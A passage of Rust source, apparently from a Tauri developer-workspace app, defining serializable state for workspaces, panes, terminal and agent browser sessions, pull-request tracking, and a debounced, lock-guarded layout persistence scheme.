use serde::{Deserialize, Serialize};
use std::collections::{HashMap, HashSet};
use std::env;
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;
use tauri::{AppHandle, Emitter, Manager, State};

const MAX_NOTIFICATIONS: usize = 500;

#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum WorkspaceType {
    Standard,
    /// The Home singleton is being retired across the Stage A→E
    /// rework. Stage B keeps the variant intact (code paths like
    /// `get_or_create_home_workspace` still construct it). Stage E
    /// deletes it and, in the SAME commit, adds `#[serde(alias =
    /// "home")]` on `Standard` so legacy SQLite rows continue to
    /// deserialise. Adding the alias now would collide with this
    /// variant and trigger a `serde_derive`-emitted
    /// `unreachable_patterns` warning that neither enum- nor
    /// variant-level `#[allow]` silences — so the alias work is
    /// deferred to Stage E.
    Home,
    /// Compatibility sink for workspace kinds retired from persisted layouts.
    /// Startup strips these workspaces before exposing state to the app.
    #[serde(other)]
    Removed,
}

impl Default for WorkspaceType {
    fn default() -> Self {
        WorkspaceType::Standard
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum TabKind {
    Terminal,
    Browser,
    Diff,
    Editor,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct TabSnapshot {
    pub tab_id: String,
    pub kind: TabKind,
    pub title: String,
    pub surface_id: Option<SurfaceId>,
    pub browser_id: Option<BrowserId>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub icon: Option<String>,
}

/// Debounces disk persistence so that rapid state changes (e.g. drag-swap +
/// multiple resize events) only result in a single write after a quiet period.
struct PersistDebouncer {
    closed: AtomicBool,
    pending: Arc<AtomicBool>,
    last_snapshot: Arc<Mutex<Option<PendingPersist>>>,
    write_lock: Arc<Mutex<()>>,
}

/// Resolve current state only under the writer gate. An emitted snapshot can
/// predate a synchronous import save even if it is queued after that save.
/// Keeping only lazy work prevents a delayed emit from overwriting newer panes.
enum PendingPersist {
    Lazy(Box<dyn Fn() -> AppStateSnapshot + Send>),
}

impl PendingPersist {
    fn resolve(self) -> AppStateSnapshot {
        match self {
            PendingPersist::Lazy(build) => build(),
        }
    }
}

impl PersistDebouncer {
    fn new() -> Self {
        Self {
            closed: AtomicBool::new(false),
            pending: Arc::new(AtomicBool::new(false)),
            last_snapshot: Arc::new(Mutex::new(None)),
            write_lock: Arc::new(Mutex::new(())),
        }
    }

    fn schedule_pending(&self, pending: PendingPersist) {
        {
            let mut guard = self.last_snapshot.lock().unwrap();
            if self.closed.load(Ordering::Acquire) {
                return;
            }
            *guard = Some(pending);
        }

        // If a background task is already running, nothing more to do.
        if self.pending.swap(true, Ordering::AcqRel) {
            return;
        }

        let pending = Arc::clone(&self.pending);
        let last_snapshot = Arc::clone(&self.last_snapshot);
        let write_lock = Arc::clone(&self.write_lock);

        std::thread::spawn(move || {
            // Wait for the quiet period before writing.
            std::thread::sleep(Duration::from_millis(500));

            let _write_guard = write_lock.lock().unwrap();
            // Take the snapshot and clear the flag while still holding the
            // mutex. This ensures no second worker can slip through the
            // pending.swap guard between the flag clear and the file write.
            let snapshot = {
                let mut guard = last_snapshot.lock().unwrap();
                pending.store(false, Ordering::Release);
                guard.take()
            };

            if let Some(snapshot) = snapshot {
                if let Err(error) = save_persisted_state(&snapshot.resolve()) {
                    eprintln!("[codemux::state] Failed to persist layout state: {error}");
                }
            }
        });
    }

    fn ensure_open(&self) -> Result<(), String> {
        if self.closed.load(Ordering::Acquire) {
            return Err("Layout persistence is closed".into());
        }
        Ok(())
    }
}

/// Schedule a persist for a mutation that produced no snapshot of its own —
/// the store is cloned once, at flush time, off the mutating thread.
pub(crate) fn schedule_persist_current<R: tauri::Runtime>(app: &AppHandle<R>) {
    let app = app.clone();
    persist_debouncer().schedule_pending(PendingPersist::Lazy(Box::new(move || {
        let state: State<'_, AppStateStore> = app.state();
        state.snapshot()
    })));
}

static PERSIST_DEBOUNCER: std::sync::OnceLock<PersistDebouncer> = std::sync::OnceLock::new();

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum LayoutCloseIntent {
    Pane(String),
    Session { workspace_id: String, session_id: String },
    Tab { workspace_id: String, tab_id: String },
    Workspace(String),
    Archive(Box<PendingArchive>),
    ConsumedArchive { workspace_id: String, archive_id: String },
}

/// Older archive journal payloads are the flattened entry alone.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub(crate) struct PendingArchive {
    #[serde(flatten)]
    pub(crate) entry: ArchivedWorkspaceSnapshot,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub(crate) restored_workspace_id: Option<String>,
    // Only these conversations followed this unarchive. The replacement can
    // already own other Hermes chats in exactly the same checkout.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub(crate) hermes_thread_ids: Option<Vec<String>>,
}

impl LayoutCloseIntent {
    pub(crate) fn archive(entry: ArchivedWorkspaceSnapshot) -> Self {
        Self::Archive(Box::new(PendingArchive { entry, restored_workspace_id: None, hermes_thread_ids: None }))
    }

    pub(crate) fn closed_workspace_id(&self) -> Option<&str> {
        match self {
            Self::Workspace(id) | Self::ConsumedArchive { workspace_id: id, .. } => Some(id),
            Self::Archive(archive) if archive.restored_workspace_id.as_deref() != Some(&archive.entry.workspace_id) => {
                Some(&archive.entry.workspace_id)
            }
            _ => None,
        }
    }
}

fn persist_debouncer() -> &'static PersistDebouncer {
    PERSIST_DEBOUNCER.get_or_init(PersistDebouncer::new)
}

/// Keep a layout removal out of an already queued save until the terminal
/// close records have been written. Run process teardown after releasing it.
pub(crate) fn with_terminal_close_layout_lock<T, E: From<String>>(
    close: impl FnOnce() -> Result<T, E>,
) -> Result<T, E> {
    let debouncer = persist_debouncer();
    let _write_guard = debouncer.write_lock.lock().unwrap();
    debouncer.ensure_open()?;
    close()
}

/// Synchronously persist the current app state. Called on app close to
/// ensure the debounced write completes before the process exits.
pub fn flush_persisted_state(store: &AppStateStore) -> Result<(), String> {
    let debouncer = persist_debouncer();
    let _write_guard = debouncer.write_lock.lock().unwrap();
    debouncer.ensure_open()?;
    debouncer.last_snapshot.lock().unwrap().take();
    let snapshot = store.snapshot();
    save_persisted_state(&snapshot)
}

/// Seal layout persistence before handing ownership to a new process.
pub(crate) fn finish_layout_persistence(store: &AppStateStore) -> Result<(), String> {
    let debouncer = persist_debouncer();
    {
        let mut pending = debouncer.last_snapshot.lock().unwrap();
        debouncer.ensure_open()?;
        debouncer.closed.store(true, Ordering::Release);
        pending.take();
    }
    // A writer that already took its snapshot owns this gate until its
    // save finishes. Wait for it before saving the final state.
    let _write_guard = debouncer.write_lock.lock().unwrap();
    save_persisted_state(&store.snapshot())
}

pub(crate) fn persist_pending_layout_closes<R: tauri::Runtime>(
    app: &AppHandle<R>,
    intents: Vec<LayoutCloseIntent>,
) {
    if intents.is_empty() {
        return;
    }
    let app = app.clone();
    tauri::async_runtime::spawn_blocking(move || {
        let store = app.state::<AppStateStore>();
        let db = app.state::<crate::database::DatabaseStore>();
        if let Err(error) = persist_layout_closes(&store, &db, &intents) {
            log::error!("Could not persist pending layout closes: {error}");
        }
    });
}

/// Commit the full removal before retiring its durable intent.
pub(crate) fn persist_layout_closes(
    store: &AppStateStore,
    db: &crate::database::DatabaseStore,
    intents: &[LayoutCloseIntent],
) -> Result<(), String> {
    let debouncer = persist_debouncer();
    let _write_guard = debouncer.write_lock.lock().unwrap();
    debouncer.ensure_open()?;
    let pending = debouncer.last_snapshot.lock().unwrap().take();
    let snapshot = store.snapshot();
    let saved = if intents.iter().any(|intent| intent.needs_replay(&snapshot)) {
        Err("A layout close has not finished".into())
    } else {
        save_persisted_state(&snapshot)
    };
    if let Err(error) = saved {
        let mut queued = debouncer.last_snapshot.lock().unwrap();
        if queued.is_none() {
            *queued = pending;
        }
        return Err(error);
    }
    // A restored backup may still contain the closed pane, tab, or workspace.
    db.settle_layout_closes(intents, &snapshot, !layout_recovery_pending())
}

/// Keep the old-to-new binding until layout.json no longer names the old
/// session. A closed successor can leave both identities absent.
#[cfg(unix)]
pub(crate) fn persist_terminal_replacements(
    store: &AppStateStore,
    db: &crate::database::DatabaseStore,
    replacements: &[crate::database::daemon_closes::PendingTerminalReplacement],
) -> Result<(), String> {
    if replacements.is_empty() {
        return Ok(());
    }
    let debouncer = persist_debouncer();
    let _write_guard = debouncer.write_lock.lock().unwrap();
    debouncer.ensure_open()?;
    let pending = debouncer.last_snapshot.lock().unwrap().take();
    let snapshot = store.snapshot();
    let saved = if replacements.iter().any(|replacement| {
        workspace_is_local(&snapshot, &replacement.workspace_id)
            && terminal_pane_for_close_intent(
                &snapshot,
                &replacement.workspace_id,
                &replacement.old_session_id,
            ).is_some()
    }) {
        Err("A terminal replacement has not finished".to_owned())
    } else {
        save_persisted_state(&snapshot)
    };
    if let Err(error) = saved {
        let mut queued = debouncer.last_snapshot.lock().unwrap();
        if queued.is_none() {
            *queued = pending;
        }
        return Err(error);
    }
    // The backup can still reference the old session after the fallback was saved.
    if layout_recovery_pending() {
        return Ok(());
    }
    let retained = retained_layouts();
    if retained.unreadable {
        return Ok(());
    }
    // A live restart hands us only its newest edge. Older journal rows can
    // connect that edge to a session in a saved recovery layout.
    let protected = if retained.is_empty() {
        HashSet::new()
    } else {
        retained.terminal_owners(&db.pending_terminal_replacements()?)
    };
    for replacement in replacements {
        if protected.contains(&(replacement.workspace_id.clone(), replacement.old_session_id.clone())) {
            continue;
        }
        db.retire_terminal_replacement(
            &replacement.workspace_id,
            &replacement.old_session_id,
            replacement.replacement_id,
        )?;
    }
    Ok(())
}

use crate::project::current_project_root;

const APP_STATE_SCHEMA_VERSION: u32 = 1;
const CODEMUX_CONFIG_VERSION: u32 = 1;
const PERSISTENCE_SCHEMA_VERSION: u32 = 1;
pub const MAX_TERMINAL_SESSIONS: usize = 8;
const DEFAULT_BROWSER_URL: &str = "about:blank";

#[derive(Debug, Clone)]
enum WorkspaceInsertBehavior {
    Horizontal,
    Smart,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum WorkspacePresetLayout {
    Single,
    Pair,
    Quad,
    Six,
    Eight,
    ShellBrowser,
    /// No surfaces, no tabs, no terminal sessions — an "empty shell"
    /// workspace whose panes are populated later by the caller
    /// (e.g. `agent_chat_create_pane` after an inline worktree
    /// creation). Matches the shape of
    /// [`create_empty_workspace_at_path`]; differs from it only in
    /// that the workspace also carries worktree metadata set by the
    /// bundled `create_worktree_workspace` command.
    Empty,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq, Hash)]
#[serde(transparent)]
pub struct WorkspaceId(pub String);

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq, Hash)]
#[serde(transparent)]
pub struct SurfaceId(pub String);

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq, Hash)]
#[serde(transparent)]
pub struct PaneId(pub String);

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq, Hash)]
#[serde(transparent)]
pub struct SessionId(pub String);

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq, Hash)]
#[serde(transparent)]
pub struct BrowserId(pub String);

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum SplitDirection {
    Horizontal,
    Vertical,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum TerminalSessionState {
    Starting,
    Ready,
    Exited,
    Failed,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct TerminalSessionSnapshot {
    pub session_id: SessionId,
    /// In-memory provenance for an ID minted in this app process and never
    /// admitted to the daemon. Restored layouts cannot prove this.
    #[serde(skip)]
    pub(crate) daemon_unused: bool,
    /// Saved scrollback can still name the legacy session this pane replaced.
    /// Only restore metadata may use this identity.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub(crate) restore_predecessor_session_id: Option<String>,
    pub title: String,
    pub shell: Option<String>,
    pub cwd: String,
    pub cols: u16,
    pub rows: u16,
    pub state: TerminalSessionState,
    pub last_message: Option<String>,
    pub exit_code: Option<u32>,
    /// The command that was written to this terminal (e.g. from a preset).
    /// Used by the session adapter system for resume detection.
    #[serde(default)]
    pub original_command: Option<String>,
    /// Adapter-captured metadata (e.g. Claude session UUID from hooks).
    /// Written immediately when hooks fire, so each pane has its own data.
    #[serde(default)]
    pub adapter_captures: std::collections::HashMap<String, String>,
}

/// Minimal immutable workspace input for PTY hydration. This deliberately
/// excludes surfaces, tabs, browser state, git counters, notifications, and
/// every other domain that made the old per-pane `snapshot()` clone expensive.
#[derive(Debug, Clone)]
pub struct PtyHydrationWorkspace {
    pub workspace_id: String,
    pub title: String,
    pub cwd: String,
    pub git_branch: Option<String>,
    pub worktree_path: Option<String>,
    pub project_root: Option<String>,
    pub project_uid: Option<String>,
    pub host_id: Option<i64>,
    pub remote_cwd: Option<String>,
    pub remote_root: Option<String>,
    pub attach_only: bool,
}

/// Minimal immutable session input for one PTY spawn/reattach.
#[derive(Debug, Clone)]
pub struct PtyHydrationSession {
    pub session_id: String,
    pub(crate) daemon_unused: bool,
    pub(crate) restore_predecessor_session_id: Option<String>,
    pub pane_id: Option<String>,
    pub cwd: String,
    pub original_command: Option<String>,
    pub adapter_captures: std::collections::HashMap<String, String>,
}

#[derive(Debug, Clone)]
pub struct PtyHydrationPlan {
    pub workspace: PtyHydrationWorkspace,
    pub sessions: Vec<PtyHydrationSession>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BrowserSessionSnapshot {
    pub browser_id: BrowserId,
    pub title: String,
    pub current_url: Option<String>,
    pub history: Vec<String>,
    pub history_index: usize,
    pub is_loading: bool,
    pub last_error: Option<String>,
    /// When set, this pane is backed by an agent browser session. The pane
    /// must start its screencast daemon with this session name so it connects
    /// to the same Chromium instance the agent's MCP commands use.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub agent_session_name: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AgentBrowserSession {
    pub session_id: String,
    pub workspace_id: WorkspaceId,
    /// Stable CLI --session name derived from workspace_id.
    pub cli_session_name: String,
    /// WebSocket stream URL (ws://localhost:9223 in this phase).
    pub stream_url: String,
    pub current_url: Option<String>,
    pub is_active: bool,
    /// Attached pane (None when detached after pane close).
    pub pane_id: Option<PaneId>,
    /// BrowserSessionSnapshot link (None when detached).
    pub browser_id: Option<BrowserId>,
    /// Set when user explicitly closes the agent's browser pane.
    /// Prevents auto-recreation until user manually reopens.
    #[serde(default)]
    pub user_dismissed: bool,
    /// The session is hosted by the right-panel deck's `browser` pane
    /// rather than by a node in the workspace pane tree.
    ///
    /// The deck lives entirely in the frontend, so there is no `PaneId`
    /// to record — but for every purpose that `pane_id` serves (the
    /// agent must not spawn a second surface; the background chip /
    /// peek overlay must stop offering to reveal a browser the user can
    /// already see) a docked session behaves exactly like an attached
    /// one. Read both through [`AgentBrowserSession::is_surfaced`]
    /// rather than testing `pane_id` alone.
    ///
    /// Mutually exclusive with `pane_id` by construction: docking closes
    /// the tree pane, and `attach_agent_browser_to_pane` clears this —
    /// one session, one visible surface.
    #[serde(default)]
    pub right_panel_docked: bool,
}

impl AgentBrowserSession {
    /// Whether the user already has a visible surface for this browser —
    /// a workspace pane-tree node *or* the right-panel deck's browser pane.
    pub fn is_surfaced(&self) -> bool {
        self.pane_id.is_some() || self.right_panel_docked
    }
}

/// What an agent pane is doing right now, as every status surface renders it.
///
/// Priority ladder (shared verbatim with `src/lib/pane-status.ts`):
/// `Permission > Working > Monitoring > Review > Idle`.
///
/// [`PaneStatus::Monitoring`] is the calm one: the agent finished its
/// deliverable but is still babysitting something in the background — a CI
/// run, a dev server, a PR poll. It outranks `Review` because a workspace with
/// a live watch loop is still *doing* something, and it sits below `Working`
/// because nobody needs to look at it. Nothing about it animates.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum PaneStatus {
    Idle,
    Working,
    Permission,
    Monitoring,
    Review,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum NotificationLevel {
    Info,
    Attention,
}

impl NotificationLevel {
    /// Parse a level string as sent by the `notify` control command / MCP tool
    /// (schema: "info" | "attention" | "error"). "info" → Info; "attention",
    /// "error", and anything unrecognized → Attention (the most severe level
    /// the enum exposes — there is no dedicated Error variant).
    pub fn from_str_or_attention(s: &str) -> Self {
        match s {
            "info" => NotificationLevel::Info,
            _ => NotificationLevel::Attention,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct NotificationSnapshot {
    pub notification_id: String,
    pub workspace_id: WorkspaceId,
    pub pane_id: Option<PaneId>,
    pub session_id: Option<SessionId>,
    pub level: NotificationLevel,
    pub message: String,
    pub read: bool,
    pub created_at_ms: u64,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum PaneNodeSnapshot {
    Terminal {
        pane_id: PaneId,
        session_id: SessionId,
        title: String,
    },
    Browser {
        pane_id: PaneId,
        browser_id: BrowserId,
        title: String,
    },
    /// Agent-chat pane. Feature-flagged behind
    /// [`FeatureFlags::enable_agent_chat`](crate::observability::FeatureFlags::enable_agent_chat);
    /// the stub renderer only shows a placeholder while the chat UI lands
    /// in a follow-up task.
    AgentChat {
        pane_id: PaneId,
        title: String,
        /// Thread identifier when a chat session has been started.
        /// `None` on a freshly-created pane that has not yet been bound
        /// to a session.
        #[serde(default)]
        thread_id: Option<String>,
        /// Provider family selected for this thread. `None` until the
        /// user picks one (or a default is applied in Step 3).
        #[serde(default)]
        provider: Option<crate::agent_provider::ProviderKind>,
        /// Working directory the thread should act on. `None` falls back
        /// to the workspace cwd at render time.
        #[serde(default)]
        cwd: Option<String>,
    },
    Split {
        pane_id: PaneId,
        direction: SplitDirection,
        child_sizes: Vec<f32>,
        children: Vec<PaneNodeSnapshot>,
    },
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SurfaceSnapshot {
    pub surface_id: SurfaceId,
    pub title: String,
    pub root: PaneNodeSnapshot,
    pub active_pane_id: PaneId,
}

/// One pull request a workspace owns.
///
/// A workspace produces a *set* of PRs, not one: an agent given a multi-part
/// plan routinely splits it into a branch and a PR per concern, and every one
/// of those PRs is the workspace's own work. The flat `pr_*` scalars below
/// name only the primary of that set and cannot represent the rest, so the
/// set lives here and the scalars are derived from its head.
///
/// Snapshot-local and re-derived on every poll, like the other git fields;
/// never synced across devices. Additive — old persisted state reads as an
/// empty vector, which the frontend treats as "fall back to the scalars".
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct WorkspacePr {
    pub number: u32,
    /// Display state, already collapsed by `PullRequestInfo::display_state`
    /// so `DRAFT` is a state here rather than a separate flag.
    pub state: String,
    pub url: String,
    pub head_branch: Option<String>,
    /// The branch this PR merges into. Stored — unlike on the scalars, where
    /// it is fetched and dropped — because it is what makes a stack legible:
    /// a PR whose base is another PR's head is stacked on it.
    pub base_branch: Option<String>,
    /// How this PR was attributed to the workspace, which decides whether
    /// lifecycle rules may act on it. `None` only on state persisted before
    /// the field existed, read by the frontend as the old single-PR rules.
    #[serde(default)]
    pub source: Option<crate::github::PrSource>,
    /// Branch checked out when worktree ownership was resolved.
    #[serde(default)]
    pub checkout_branch: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WorkspaceSnapshot {
    pub workspace_id: WorkspaceId,
    pub title: String,
    pub workspace_type: WorkspaceType,
    pub cwd: String,
    /// Whether this workspace's directory is inside a git repository
    /// (`find_git_root` resolves). Non-git folders are first-class:
    /// they run in plain-directory mode (no worktrees, no diffs, no
    /// checkpoints) and the UI offers an explicit "Initialize Git"
    /// action instead of hiding everything silently. Stamped by
    /// `populate_git_info` alongside the other git fields. Additive;
    /// old persisted snapshots deserialize as `true` (optimistic, like
    /// the pre-field behavior) and are corrected on the first refresh.
    #[serde(default = "default_true")]
    pub is_git: bool,
    pub git_branch: Option<String>,
    #[serde(default)]
    pub git_ahead: u32,
    #[serde(default)]
    pub git_behind: u32,
    #[serde(default)]
    pub git_additions: u32,
    #[serde(default)]
    pub git_deletions: u32,
    #[serde(default)]
    pub git_changed_files: u32,
    pub notification_count: u32,
    pub latest_agent_state: Option<String>,
    #[serde(default)]
    pub worktree_path: Option<String>,
    #[serde(default)]
    pub project_root: Option<String>,
    /// Stable, deterministic project identity — `UUIDv5(canonical git
    /// remote ?? project_root)`, see `crate::project_identity`. Stamped
    /// at create time (when `project_root` is set). Shared by a repo's
    /// main checkout and its worktrees, and identical on every device
    /// that has the same repo. Additive; old persisted state
    /// deserializes as `None`.
    #[serde(default)]
    pub project_uid: Option<String>,
    /// `"main"` (repo root checkout) | `"worktree"` (per-branch git
    /// worktree). Derived from `worktree_path` at create time.
    #[serde(default)]
    pub workspace_kind: Option<String>,
    /// True when this workspace is the repo's protected default-branch
    /// root checkout — the genuine main checkout (not a linked worktree,
    /// not a bare repo, and not a divergent full copy under
    /// `~/.codemux/worktrees/`) on its default branch. The overview must
    /// not let a protected workspace be deleted like a disposable
    /// worktree. Stamped at create time (and backfilled at boot) by
    /// `crate::git::is_protected_repo_root`. Additive; old persisted
    /// state deserializes as `false`.
    #[serde(default)]
    pub protected: bool,
    /// True when this workspace's checkout is a *divergent full copy* of
    /// a repo (its own `.git` object store) living in the worktrees tree
    /// — the legacy artifact of the old default-branch push/pull. It is
    /// NOT linked to the real repo's history and will drift from it. The
    /// overview surfaces a warning so the user can re-pull cleanly. New
    /// adoptions land repo roots under `~/.codemux/projects/` and never
    /// produce this. Additive; old snapshots read as `false`.
    #[serde(default)]
    pub divergent_copy: bool,
    #[serde(default)]
    pub pr_number: Option<u32>,
    #[serde(default)]
    pub pr_state: Option<String>,
    #[serde(default)]
    pub pr_url: Option<String>,
    /// Head branch of the associated PR, as GitHub reports it.
    ///
    /// Normally this equals `git_branch`. It differs when the association
    /// came from the sidebar's badge-only fallback — a PR opened from a
    /// branch this worktree checked out recently and then left (an agent
    /// that branched off, pushed, opened a PR, and checked the worktree
    /// back). That badge is worth showing; the *conclusions* drawn from a
    /// PR are not, so the sidebar's PR-completion auto-settle requires this
    /// to match the checked-out branch. A side branch merging says nothing
    /// about whether this workspace's own work is finished.
    ///
    /// Snapshot-local, like the other derived git fields: it is re-derived
    /// on every poll from the checkout in front of us and is never synced
    /// across devices. Additive — old persisted state reads as `None`,
    /// which the frontend treats as the pre-field (matching) case.
    #[serde(default)]
    pub pr_head_branch: Option<String>,
    /// Every PR this workspace owns, primary first.
    ///
    /// The `pr_*` scalars above are this list's head, kept as separate fields
    /// because every existing workspace-scoped surface reads them. An empty
    /// list means "no PRs found", not "not looked up yet" — the pollers clear
    /// and rewrite it wholesale, on the same Write/Clear/Preserve contract as
    /// the scalars.
    #[serde(default)]
    pub prs: Vec<WorkspacePr>,
    /// Branch this worktree was created from (the explicit base, or the
    /// repo's checked-out branch when none was given). Recorded once at
    /// create time; `None` for checkouts of an existing branch and for
    /// workspaces created before this field existed. Additive.
    #[serde(default)]
    pub base_branch: Option<String>,
    /// Which hosting product this checkout's remotes point at
    /// (`"github"`, `"gitlab"`, …), as classified by
    /// `crate::git_provider::detect_provider`. `None` means no remote,
    /// or a host nothing recognises — never "not checked yet in a way
    /// the UI should distinguish".
    ///
    /// Snapshot-local and re-derived by the pollers alongside the PR
    /// pill, exactly like the other derived git fields; it is never
    /// synced across devices. Additive — old persisted state reads as
    /// `None`, which the frontend treats as GitHub wording for back-compat.
    #[serde(default)]
    pub provider_kind: Option<String>,
    #[serde(default)]
    pub linked_issue: Option<crate::github::LinkedIssue>,
    /// When true, agent-completion desktop notifications for panes in this
    /// workspace are suppressed. Only the OS popup is gated — the status
    /// pills (working spinner, review/permission dots) are unaffected.
    #[serde(default)]
    pub notifications_muted: bool,
    /// Ms epoch when the user pinned this workspace to the top of the
    /// workspace inbox. A pin is a visibility override: the frontend renders
    /// the workspace in the pinned block even when its persisted inbox
    /// lifecycle would otherwise classify it as snoozed or settled. Clearing
    /// the pin reveals that underlying lifecycle again. Additive; old layouts
    /// deserialize as `None`.
    #[serde(default)]
    pub pinned_at: Option<i64>,
    #[serde(default)]
    pub tabs: Vec<TabSnapshot>,
    #[serde(default)]
    pub active_tab_id: String,
    pub active_surface_id: SurfaceId,
    pub surfaces: Vec<SurfaceSnapshot>,
    /// Which host this workspace runs on. `None` means local (this
    /// device). When set, refers to a row id in the local `hosts`
    /// table (the SQLite primary key, not the cloud server_id, so
    /// reassignment after sync just bumps the row's `server_id`
    /// without breaking workspace references).
    ///
    /// Added in step 2b of the cloud-push series. Strictly additive —
    /// existing persisted workspaces deserialize as `None` thanks to
    /// `#[serde(default)]`, and all today-shipping code paths treat
    /// `None` as "local" exactly as before.
    #[serde(default)]
    pub host_id: Option<i64>,
    /// The actual working directory of this workspace **on its host**.
    /// `None` for ordinary local workspaces and for pushed workspaces
    /// (which land at a deterministic `conventional_remote_path`). It is
    /// set for "open on host" / attach-in-place workspaces, where the
    /// host directory was discovered by the inventory poller and lives at
    /// an arbitrary path the desktop can't reconstruct. When set, the
    /// daemon-backed terminal spawns into this exact path on the remote
    /// instead of the reconstructed conventional path. Additive; old
    /// snapshots deserialize as `None`.
    #[serde(default)]
    pub remote_cwd: Option<String>,
    /// The project's checkout **on its host** for an attach-in-place
    /// workspace. Terminal and agent env name it as the project root there
    /// (falling back to `remote_cwd`) instead of `project_root`, which for
    /// a thread started on a device stays this computer's path so the
    /// sidebar groups it with the local project. `None` elsewhere.
    /// Additive; old snapshots deserialize as `None`.
    #[serde(default)]
    pub remote_root: Option<String>,
    /// True when this workspace is operated **in place on its host with no
    /// local copy of the files**. Created by `workspace_open_on_host`. The
    /// `cwd`/`worktree_path` are host paths that do not exist on this
    /// device, so local-filesystem work (git info, worktree deletion,
    /// re-push) is skipped and the only teardown is a detach
    /// (`close_workspace` — never `close_workspace_with_worktree`), which
    /// leaves the host process running. Additive; old snapshots
    /// deserialize as `false`.
    #[serde(default)]
    pub attach_only: bool,
    /// Persisted import-shell provenance, independent of mutable host metadata
    /// and pane bindings. Only import/recovery sets true; opening an ordinary
    /// live workspace sets false, even at a shared CWD. Tab selection never
    /// clears it. None denotes a layout written before this field existed.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub imported_snapshot_only: Option<bool>,
    /// Ms epoch of the last time an agent in this workspace genuinely did
    /// something — stamped when any of its panes transitions to a
    /// non-idle status (working / waiting on permission / finished
    /// review), and at create time.
    ///
    /// It is deliberately backend-owned and persisted: the sidebar's
    /// idle sweep decides whether to hide a workspace after N days of
    /// silence, and a stamp invented by the frontend the first time it
    /// laid eyes on a workspace resets that clock on every reinstall and
    /// throws away the real history it is supposed to be measuring.
    ///
    /// Workspaces persisted before this field existed get a one-time
    /// boot backfill (`backfill_workspace_activity`); `None` survives
    /// only when nothing on disk can date the checkout, and the frontend
    /// reads `None` as "unknown" and refuses to sweep on it. Additive;
    /// old persisted state deserializes as `None`.
    #[serde(default)]
    pub last_active_at: Option<i64>,
    /// Ms epoch of the last time the user had this workspace focused.
    /// Stamped on both edges of a switch — when the workspace becomes
    /// active, and again when the user switches away from it, since a
    /// visit that ends now is a visit that lasted until now. Stamping
    /// only the entry edge would mark work the user watched finish as
    /// unread the moment they leave it.
    ///
    /// Kept apart from `last_active_at` on purpose — looking at a
    /// workspace is not the agent working in it, so collapsing the two
    /// would let a glance keep dead work permanently unswept. Additive;
    /// old persisted state deserializes as `None`.
    #[serde(default)]
    pub last_visited_at: Option<i64>,
    /// The workspace whose chat started this one: set when the user starts
    /// one of an agent's suggested follow-up tasks, which runs as its own
    /// workspace on a git worktree branched from that workspace's commit.
    /// The sidebar links the child back ("from <parent>") and nests it under
    /// the parent. May name a workspace that has since closed. Persisted and
    /// kept across archive/restore; not synced. Additive; old snapshots
    /// deserialize as `None`.
    #[serde(default)]
    pub parent_workspace_id: Option<String>,
}

impl WorkspaceSnapshot {
    fn migrate_legacy_tab(&mut self) {
        if self.workspace_type == WorkspaceType::Standard
            && self.tabs.is_empty()
            && !self.surfaces.is_empty()
        {
            let surface_id = self.surfaces[0].surface_id.clone();
            // A close can be journaled before the migrated layout is saved.
            // Derive the tab ID from the persisted surface so replay can find it.
            let tab_id = format!("legacy-tab-{}", surface_id.0);
            self.tabs.push(TabSnapshot {
                tab_id: tab_id.clone(),
                kind: TabKind::Terminal,
                title: "Terminal".into(),
                surface_id: Some(surface_id),
                browser_id: None,
                icon: None,
            });
            self.active_tab_id = tab_id;
        }
    }

    /// A workspace started for an agent's chat: it borrows the folder of
    /// the workspace it came from and owns no files.
    pub fn is_chat_child(&self) -> bool {
        self.parent_workspace_id.is_some() && self.worktree_path.is_none()
    }

    /// Operated in place on a remote host: its folders are host paths, so
    /// they say nothing about this computer's files, even when spelled like
    /// a local checkout.
    pub fn is_remote_only(&self) -> bool {
        self.attach_only && !self.is_local_import_snapshot_only()
    }

    /// Legacy import shells were the only attach-only workspaces without a
    /// host id or remote cwd. Remote attach-in-place shells retain remote_cwd
    /// even on host reassignment. New layouts use explicit provenance so host
    /// or pane metadata changes cannot silently grant checkout write intent.
    pub fn is_local_import_snapshot_only(&self) -> bool {
        self.imported_snapshot_only
            .unwrap_or(self.attach_only && self.host_id.is_none() && self.remote_cwd.is_none())
    }
}

/// A workspace the user archived: the workspace itself is closed (no
/// sessions, no sidebar row) but its files stay on disk and enough
